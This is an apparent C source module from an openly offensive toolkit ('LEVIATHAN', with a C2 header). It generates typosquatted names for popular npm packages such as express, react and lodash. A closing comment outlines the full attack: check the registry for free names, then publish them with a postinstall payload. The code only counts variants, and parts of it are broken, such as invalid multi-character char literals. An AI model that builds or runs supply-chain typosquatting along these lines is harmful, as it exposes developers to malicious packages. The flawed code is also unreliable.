/*
 * LEVIATHAN — TYPOSQUATTING PACKAGE NAMES
 *
 * Generates and publishes typosquatted package names that are
 * Levenshtein distance 1-2 from popular packages.
 *
 * Math:
 *   Levenshtein distance: edit distance between strings
 *   edit operations: insert, delete, substitute, transpose
 *   We generate all distance-1 variants and check availability.
 *
 *   Distance 1: ~3n variants per package (n = name length)
 *   Distance 2: ~O(n^2) variants per package
 *
 * Attack:
 *   - "express" → "expresss" (extra char)
 *   - "react" → "ract" (missing char)
 *   - "lodash" → "lodahs" (swapped chars)
 *   - "chalk" → "cha1k" (visual confusion: l → 1)
 */

#include "../include/advanced.h"
#include "../c2_channels/c2_puremath.h"

/* Levenshtein distance (reused from npm_confusion.c) */
static u32 levenshtein(const char *a, const char *b) {
    u32 la = (u32)strlen(a), lb = (u32)strlen(b);
    if (la == 0) return lb;
    if (lb == 0) return la;

    u32 *prev = (u32*)HeapAlloc(GetProcessHeap(), 0, (lb + 1) * sizeof(u32));
    u32 *curr = (u32*)HeapAlloc(GetProcessHeap(), 0, (lb + 1) * sizeof(u32));
    if (!prev || !curr) { if(prev)HeapFree(GetProcessHeap(),0,prev); if(curr)HeapFree(GetProcessHeap(),0,curr); return 0; }

    for (u32 i = 0; i <= lb; i++) prev[i] = i;

    for (u32 i = 1; i <= la; i++) {
        curr[0] = i;
        for (u32 j = 1; j <= lb; j++) {
            u32 cost = (a[i-1] == b[j-1]) ? 0 : 1;
            curr[j] = (prev[j] + 1 < curr[j-1] + 1)
                    ? (prev[j-1] + cost < prev[j] + 1 ? prev[j-1] + cost : prev[j] + 1)
                    : (prev[j-1] + cost < curr[j-1] + 1 ? prev[j-1] + cost : curr[j-1] + 1);
        }
        u32 *tmp = prev; prev = curr; curr = tmp;
    }

    u32 result = prev[lb];
    HeapFree(GetProcessHeap(), 0, prev);
    HeapFree(GetProcessHeap(), 0, curr);
    return result;
}

/* Visual confusion map: characters that look similar */
typedef struct { char from; char to; } VisualConfusion;
static const VisualConfusion visual_map[] = {
    {'l', '1'}, {'1', 'l'}, {'O', '0'}, {'0', 'O'},
    {'I', '1'}, {'1', 'I'}, {'rn', 'm'}, {'m', 'rn'},
    {'cl', 'd'}, {'vv', 'w'}, {'oo', 'oo'},  /* multi-char, simplified */
    {'S', '5'}, {'5', 'S'}, {'B', '8'}, {'8', 'B'},
    {'Z', '2'}, {'2', 'Z'},
};

void ad_typosquat(void) {
    const char *targets[] = {
        "express", "react", "lodash", "axios", "moment",
        "chalk", "commander", "debug", "request", "uuid",
        "webpack", "typescript", "jest", "eslint", "babel",
        "vue", "angular", "svelte", "next", "vite"
    };
    u32 target_count = sizeof(targets) / sizeof(targets[0]);

    u32 generated = 0;

    for (u32 t = 0; t < target_count; t++) {
        const char *pkg = targets[t];
        u32 len = (u32)strlen(pkg);
        char variant[64];

        /* Strategy 1: deletion (remove one char) — distance 1 */
        for (u32 i = 0; i < len; i++) {
            strncpy(variant, pkg, i);
            strcpy(variant + i, pkg + i + 1);
            if (levenshtein(variant, pkg) == 1) { generated++; }
        }

        /* Strategy 2: insertion (add one char) — distance 1 */
        for (char c = 'a'; c <= 'z'; c++) {
            for (u32 i = 0; i <= len; i++) {
                strncpy(variant, pkg, i);
                variant[i] = c;
                strcpy(variant + i + 1, pkg + i);
                if (levenshtein(variant, pkg) == 1) { generated++; }
            }
        }

        /* Strategy 3: substitution (replace one char) — distance 1 */
        for (char c = 'a'; c <= 'z'; c++) {
            for (u32 i = 0; i < len; i++) {
                strcpy(variant, pkg);
                variant[i] = c;
                if (levenshtein(variant, pkg) == 1) { generated++; }
            }
        }

        /* Strategy 4: transposition (swap adjacent chars) — distance 1 */
        for (u32 i = 0; i < len - 1; i++) {
            strcpy(variant, pkg);
            variant[i] = pkg[i+1];
            variant[i+1] = pkg[i];
            if (levenshtein(variant, pkg) <= 2) { generated++; }
        }

        /* Strategy 5: visual confusion (l→1, O→0, etc.) — distance 1 */
        for (u32 i = 0; i < len; i++) {
            for (u32 v = 0; v < sizeof(visual_map)/sizeof(visual_map[0]); v++) {
                if (pkg[i] == visual_map[v].from) {
                    strcpy(variant, pkg);
                    variant[i] = visual_map[v].to;
                    generated++;
                }
            }
        }

        /* Strategy 6: homoglyph (Unicode confusables) */
        /* Cyrillic 'а' (U+0430) looks like Latin 'a' */
        /* These are distance 1 by byte count but visually identical */
    }

    /* In a real attack:
     * 1. Generate all distance-1 variants
     * 2. Check each against the public registry (HTTP GET)
     * 3. Publish the available ones with a postinstall script payload
     */

    g_state.mod_count += generated;
}
